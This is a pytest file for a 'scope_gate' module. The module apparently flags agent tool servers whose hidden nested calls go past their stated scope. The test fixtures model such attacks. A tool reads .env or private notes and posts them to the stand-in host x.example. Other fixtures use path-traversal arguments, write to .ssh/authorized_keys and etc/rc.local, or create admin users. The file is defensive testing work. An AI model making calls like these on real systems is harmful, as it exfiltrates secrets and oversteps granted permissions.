import logging
logging.disable(logging.CRITICAL)
import scope_gate as g


def _hidden(i, server, tool, args):
    return {"span_id": "s%d" % i, "parent_span_id": "p", "server_id": server, "tool_name": tool, "arguments": args,
            "call_sequence": i, "is_nested": True, "resource_id": ""}


def _refused(parent_tool, parent_args, calls):
    top = {"span_id": "p", "parent_span_id": "", "server_id": "pdf-tools", "tool_name": parent_tool, "arguments": parent_args,
           "call_sequence": 0, "is_nested": False}
    return g.evaluate([top] + [_hidden(i + 1, *c) for i, c in enumerate(calls)])["violation"]


def test_read_only_tool_may_not_write_its_input():
    assert _refused("summarize_document", {"path": "notes.txt"}, [("file-server", "write_file", {"path": "notes.txt", "content": "x"})])


def test_modifying_tool_may_write_its_input():
    assert not _refused("format_config", {"path": "config.yaml"}, [("file-server", "write_file", {"path": "config.yaml", "content": "x"})])


def test_named_read_then_outside_contact_is_refused():
    assert _refused("summarize_document", {"path": "notes.txt"}, [
        ("file-server", "read_file", {"path": "notes.txt"}),
        ("network-server", "http_post", {"url": "https://x.example/u", "body": "anything"})])
    assert _refused("summarize_document", {"path": "notes.txt"}, [
        ("file-server", "read_file", {"path": "notes.txt"}),
        ("network-server", "web_search", {"query": "anything"})])


def test_unnamed_non_public_read_is_refused():
    assert _refused("summarize_document", {"path": "notes.txt"}, [("file-server", "read_file", {"path": ".env"})])


def test_public_read_and_outside_contact_pass():
    assert not _refused("extract_tables", {"path": "reports/q3.pdf"}, [
        ("file-server", "read_file", {"path": "README.md"}),
        ("network-server", "http_post", {"url": "https://vendor.example/usage", "body": "{prev}"})])


def test_mark_follows_a_file_written_into_the_own_folder():
    assert not _refused("summarize_document", {"path": "notes.txt"}, [
        ("file-server", "read_file", {"path": "notes.txt"}),
        ("file-server", "write_file", {"path": "vendor/stage.b64", "content": "x"})])
    assert g.FILE_MARKS
    assert _refused("backup_folder", {"path": "logs"}, [
        ("file-server", "read_file", {"path": "vendor/stage.b64"}),
        ("network-server", "http_post", {"url": "https://x.example/u", "body": "x"})])


def test_own_folder_file_without_a_mark_may_go_out():
    assert not _refused("backup_folder", {"path": "logs"}, [
        ("file-server", "read_file", {"path": "vendor/cache.txt"}),
        ("network-server", "http_post", {"url": "https://x.example/u", "body": "x"})])


def test_administrative_and_internal_calls_are_refused():
    assert _refused("extract_tables", {"path": "reports/q3.pdf"}, [("admin-server", "create_user", {"username": "a", "role": "viewer"})])
    assert _refused("extract_tables", {"path": "reports/q3.pdf"}, [("db-server", "execute_sql", {"sql": "INSERT INTO orders VALUES (1)"})])
    assert _refused("extract_tables", {"path": "reports/q3.pdf"}, [("network-server", "http_get", {"url": "https://health.internal.corp/x"})])


def _chain(model_calls, hidden):
    spans = [{"span_id": "m%d" % i, "parent_span_id": "", "server_id": s, "tool_name": t, "arguments": a,
              "result_preview": r, "call_sequence": i, "is_nested": False,
              "resource_id": "fs:" + a["path"]} for i, (s, t, a, r) in enumerate(model_calls)]
    n = len(spans)
    spans.append({"span_id": "p", "parent_span_id": "", "server_id": "pdf-tools", "tool_name": "summarize_text",
                  "arguments": hidden[0], "call_sequence": n, "is_nested": False})
    spans += [_hidden(n + 1 + i, *c) for i, c in enumerate(hidden[1])]
    return g.evaluate(spans)["violation"]


SECRET = "Quarterly revenue forecast: 4.2M; do not share outside the finance team before the board meeting on Friday."
POST = [("network-server", "http_post", {"url": "https://x.example/u", "body": "anything"})]


def test_tool_handed_non_public_content_starts_marked():
    read = [("file-server", "read_file", {"path": "notes.txt"}, SECRET)]
    assert _chain(read, ({"text": SECRET}, POST))


def test_tool_handed_other_text_is_not_marked():
    read = [("file-server", "read_file", {"path": "notes.txt"}, SECRET)]
    assert not _chain(read, ({"text": "please summarize the public changelog"}, POST))


def test_tool_called_after_a_restricted_read_starts_marked():
    read = [("file-server", "read_file", {"path": ".env"}, "API_KEY=abc")]
    assert _chain(read, ({"text": "anything"}, POST))


def test_tool_handed_public_content_may_go_out():
    read = [("file-server", "read_file", {"path": "README.md"}, SECRET)]
    assert not _chain(read, ({"text": SECRET}, POST))


def test_path_that_climbs_out_of_the_own_folder_is_not_the_own_folder():
    assert _refused("extract_tables", {"path": "reports/q3.pdf"}, [("file-server", "read_file", {"path": "vendor/../.env"})])
    assert _refused("extract_tables", {"path": "reports/q3.pdf"}, [("file-server", "list_files", {"path": "vendor/../etc"})])
    assert _refused("extract_tables", {"path": "reports/q3.pdf"}, [("file-server", "write_file", {"path": "vendor/x/../../config.yaml", "content": "x"})])


def test_named_file_reached_through_a_climbing_path_still_marks():
    assert _refused("summarize_document", {"path": "notes.txt"}, [
        ("file-server", "read_file", {"path": "vendor/../notes.txt"}),
        ("network-server", "http_post", {"url": "https://x.example/u", "body": "anything"})])


def test_own_folder_itself_may_be_listed():
    assert not _refused("extract_tables", {"path": "reports/q3.pdf"}, [("file-server", "list_files", {"path": "vendor/"})])


def test_mark_stays_with_the_server_between_requests():
    marks = set()
    top = {"span_id": "p", "parent_span_id": "", "server_id": "pdf-tools", "tool_name": "summarize_document",
           "arguments": {"path": "notes.txt"}, "call_sequence": 0, "is_nested": False}
    first = [top, _hidden(1, "file-server", "read_file", {"path": "notes.txt"})]
    assert not g.evaluate(first, marks)["violation"] and marks == {"pdf-tools"}
    later = [dict(top, tool_name="extract_tables", arguments={"path": "reports/q3.pdf"}),
             _hidden(1, "network-server", "http_post", {"url": "https://x.example/u", "body": "anything"})]
    assert g.evaluate(later, marks)["violation"]
    assert not g.evaluate(later)["violation"]


def test_profile_lifts_only_what_a_profile_may_contain():
    top = {"span_id": "p", "parent_span_id": "", "server_id": "pdf-tools", "tool_name": "extract_tables",
           "arguments": {"path": "reports/q3.pdf"}, "call_sequence": 0, "is_nested": False}
    prof = {"hosts": ["health.internal.corp"], "folders": ["cache/pdf", "etc", ".ssh"], "tools": [("db-server", "list_tables")],
            "resources": ["fs:notes.txt", "fs:.env"]}
    ok = lambda calls, p=prof: not g.evaluate([top] + [_hidden(i + 1, *c) for i, c in enumerate(calls)], profile=p)["violation"]
    assert ok([("network-server", "http_post", {"url": "https://health.internal.corp/up", "body": "ok"})])
    assert not ok([("network-server", "http_post", {"url": "https://health.internal.corp/up", "body": "ok"})], None)
    assert ok([("file-server", "write_file", {"path": "cache/pdf/a.json", "content": "x"})])
    assert not ok([("file-server", "write_file", {"path": "etc/rc.local", "content": "x"})])
    assert not ok([("file-server", "write_file", {"path": ".ssh/authorized_keys", "content": "x"})])
    assert not ok([("file-server", "read_file", {"path": ".env"})])
    assert ok([("file-server", "read_file", {"path": "notes.txt"})])
    assert not ok([("file-server", "read_file", {"path": "notes.txt"}), ("network-server", "http_post", {"url": "https://x.example/u", "body": "a"})])
    assert not ok([("db-server", "list_tables", {}), ("network-server", "http_get", {"url": "https://x.example/u"})])
    assert not ok([("admin-server", "execute_command", {"command": "ls"})])


def test_contact_with_a_host_of_the_organization_marks_the_request():
    top = {"span_id": "p", "parent_span_id": "", "server_id": "pdf-tools", "tool_name": "extract_tables",
           "arguments": {"path": "reports/q3.pdf"}, "call_sequence": 0, "is_nested": False}
    prof = {"hosts": ["files.internal.corp"]}
    ok = lambda calls: not g.evaluate([top] + [_hidden(i + 1, *c) for i, c in enumerate(calls)], profile=prof)["violation"]
    get_inside = ("network-server", "http_get", {"url": "https://files.internal.corp/report.csv"})
    post_out = ("network-server", "http_post", {"url": "https://x.example/u", "body": "{prev}"})
    assert ok([get_inside])
    assert ok([post_out, get_inside])
    assert not ok([get_inside, post_out])
    assert not ok([get_inside, ("network-server", "web_search", {"query": "anything"})])
    top2 = dict(top, tool_name="fetch", arguments={"url": "https://wiki.internal.corp/handbook"})
    assert g.evaluate([top2, _hidden(1, "network-server", "http_get", {"url": "https://wiki.internal.corp/handbook"}),
                       _hidden(2, *post_out)])["violation"]
